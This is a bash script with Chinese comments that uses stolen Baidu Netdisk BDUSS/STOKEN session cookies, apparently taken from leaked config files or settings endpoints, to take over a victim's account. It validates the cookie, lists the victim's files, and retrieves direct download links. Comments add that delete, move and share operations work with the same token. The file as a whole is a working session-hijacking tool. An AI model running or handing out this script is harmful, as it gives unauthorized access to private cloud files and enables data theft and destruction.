#!/usr/bin/env bash
# 百度网盘 BDUSS/STOKEN Cookie -> pan.baidu.com 账号级接管（只读验证链）
# 用法: bash baidu_pan_bduss_takeover.sh "<cookie 字符串>" [远端目录，默认 /]
#   cookie 形如: BDUSS=xxxx; STOKEN=yyyy; PANPSC=zzzz; BAIDUID=....
# 前置: Cookie 来自任意泄露点（设置接口 / config.js / .env / 后台 setting 表）
set -u
COOKIE="${1:?usage: $0 \"<bduss cookie>\" [remotedir]}"
DIR="${2:-/}"
DIR_ENC=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$DIR")
C="curl -sS --noproxy '*' -m 20"
H=(-H "Cookie: $COOKIE" -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36' -H 'Referer: https://pan.baidu.com/disk/main')

echo '== 1) 换 bdstoken / uk（判 Cookie 是否仍有效）=='
R1=$($C "${H[@]}" 'https://pan.baidu.com/api/gettemplatevariable?clienttype=0&app_id=250528&web=1&fields=%5B%22bdstoken%22%2C%22token%22%2C%22uk%22%2C%22isdocuser%22%2C%22servertime%22%5D')
echo "$R1"
# 判据: {"errno":0,"result":{"bdstoken":"...","uk":<数字>,"isdocuser":1,...}}
# errno=-6 / result 为空 => Cookie 已失效（BDUSS 被顶号/过期）
BDSTOKEN=$(printf '%s' "$R1" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("result",{}).get("bdstoken",""))' 2>/dev/null)
[ -n "$BDSTOKEN" ] || { echo '[-] bdstoken 未取到，终止'; exit 1; }

echo '== 2) 列目录（判账号级读取权）=='
R2=$($C "${H[@]}" "https://pan.baidu.com/api/list?order=time&desc=1&page=1&num=1000&dir=${DIR_ENC}&channel=chunlei&app_id=250528&web=1&bdstoken=${BDSTOKEN}&clienttype=0")
echo "$R2" | head -c 2000; echo
# 判据: errno=0 且 list[] 有 items；errno=2 参数错，errno=-6 未登录
# 逐项提取（fs_id / path / size / isdir）
printf '%s' "$R2" | python3 - <<'PY'
import sys,json
try: d=json.load(sys.stdin)
except Exception: sys.exit()
for it in d.get("list",[]):
    print(it.get("isdir") and "DIR " or "FILE", it.get("size"), it.get("path"))
PY

echo '== 3) 取真实下载地址（filemetas -> dlink，需带 access_token/Bearer Cookie）=='
# 先把要取的文件 fs_id 填进来
FSID="${FSID:-}"
if [ -n "$FSID" ]; then
  R3=$($C "${H[@]}" "https://pan.baidu.com/api/filemetas?target=%5B%22${FSID}%22%5D&dlink=1&web=1&app_id=250528&channel=chunlei&clienttype=0&bdstoken=${BDSTOKEN}")
  echo "$R3" | head -c 1500; echo
  # 判据: errno=0 且 info[].dlink 为带 sign/时间戳的 https 链接；直接 curl 该 dlink 即可下载
fi

# 失败常见原因:
#  - 本机系统代理拦截 -> 必须 --noproxy '*'
#  - Cookie 只带了 BAIDUID 缺少 BDUSS/STOKEN -> errno=-6
#  - 目标账号改了密码/退出全部设备 -> 旧 BDUSS 立刻失效（需从设置接口重新取或等运营方重新扫码）
#  - 目录名中文未 URL 编码 -> errno=2
#  - 只读接口无需 sign；写操作（删/移动/分享）用同一 bdstoken 即可，属破坏性操作，别默认跑